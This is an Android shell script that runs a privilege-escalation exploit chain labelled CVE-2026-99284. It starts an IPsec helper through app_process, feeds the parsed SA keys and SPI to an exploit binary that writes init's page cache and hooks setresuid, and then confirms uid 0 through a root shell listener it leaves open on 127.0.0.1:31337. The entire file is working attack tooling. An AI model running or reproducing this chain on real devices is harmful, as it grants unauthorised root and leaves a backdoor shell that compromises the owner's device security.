#!/system/bin/sh
# CVE-2026-99284 universal page-cache write (temp uid 0, shell context).
#
# Chain:
#   1. ipsec-setup.jar runs via app_process as shell (uid 2000) and builds a
#      loopback transport-mode SA exactly like the original APK activity. It
#      prints one machine-readable IPSEC line, then sleeps forever holding
#      the SA objects alive (the kernel SA is torn down if the process dies,
#      so it is a parked parent: never kill it).
#   2. exp99284 reads the SA parameters from that line, writes init's page
#      cache through the NFQUEUE/ESP path, and hooks libc setresuid.
#   3. The root child listens on 127.0.0.1:31337. Verification runs `id`
#      through that listener and expects uid=0.
#
# Output contract: ROOT DONE | FAIL=<reason> | PARKED=1
# Root is per-boot: gone after reboot, no module, no manager needed.

WORK=/data/local/tmp/weback
A=$WORK/assets
LOG=$WORK/run99284.log
IPSEC_LOG=$WORK/ipsec99284.env

fail() {
    echo "FAIL=$1"
    exit 1
}

[ -x "$A/exp99284" ] || fail "exp99284_missing"
[ -f "$A/ipsec-setup.jar" ] || fail "ipsec_setup_missing"

echo "[*] CVE-2026-99284 page-cache write (temp root, shell context)"

# Already rooted this boot? The listener survives, so verify and bail early.
if printf 'id\n' | timeout 5 toybox nc 127.0.0.1 31337 2>/dev/null | grep -q 'uid=0'; then
    echo "[OK] root listener already live (uid=0), nothing to do"
    echo "ROOT DONE"
    exit 0
fi

# Start the SA holder in the background. It stays alive after this runner
# exits; killing it would drop the SA.
rm -f "$IPSEC_LOG"
CLASSPATH="$A/ipsec-setup.jar" app_process / com.weback.ipsec.IpsecSetup \
    --mode 99284 --encap-port 45000 >"$IPSEC_LOG" 2>&1 &
HELPER_PID=$!
echo "[*] ipsec-setup helper pid=$HELPER_PID (parked parent, do not kill)"

# Wait for the machine-readable SA line.
I=0
while [ $I -lt 40 ]; do
    if grep -q '^IPSEC mode=99284' "$IPSEC_LOG" 2>/dev/null; then
        break
    fi
    if grep -q '^IPSEC error=' "$IPSEC_LOG" 2>/dev/null; then
        cat "$IPSEC_LOG"
        fail "ipsec_setup_failed"
    fi
    I=$((I + 1))
    sleep 0.5
done
grep -q '^IPSEC mode=99284' "$IPSEC_LOG" || { cat "$IPSEC_LOG"; fail "ipsec_setup_timeout"; }

SENDER_PORT=$(sed -n 's/.*sender_port=\([0-9]*\).*/\1/p' "$IPSEC_LOG" | head -1)
INNER_PORT=$(sed -n 's/.*inner_port=\([0-9]*\).*/\1/p' "$IPSEC_LOG" | head -1)
SPI=$(sed -n 's/.*spi=\(0x[0-9a-f]*\).*/\1/p' "$IPSEC_LOG" | head -1)
KEY=$(sed -n 's/.*key=\([0-9a-f]*\).*/\1/p' "$IPSEC_LOG" | head -1)
[ -n "$SENDER_PORT" ] && [ -n "$INNER_PORT" ] && [ -n "$SPI" ] && [ -n "$KEY" ] \
    || fail "ipsec_parse_failed"
echo "[OK] SA ready: sender=$SENDER_PORT inner=$INNER_PORT spi=$SPI"

# Fire the exploit. It polls for the written bytes and exits on its own.
"$A/exp99284" --encap-port 45000 --sender-port "$SENDER_PORT" \
    --inner-port "$INNER_PORT" --spi "$SPI" --aes-key "$KEY" >"$LOG" 2>&1
RC=$?
tail -5 "$LOG"
if [ $RC -ne 0 ]; then
    echo "[!!] exp99284 exit=$RC"
    fail "exploit_exit_$RC"
fi

# Verify through the root listener.
ID_OUT=$(printf 'id\n' | timeout 5 toybox nc 127.0.0.1 31337 2>/dev/null)
echo "$ID_OUT"
if echo "$ID_OUT" | grep -q 'uid=0'; then
    echo "[OK] uid=0 via 127.0.0.1:31337"
    echo "ROOT DONE"
    exit 0
fi
fail "no_root_listener"
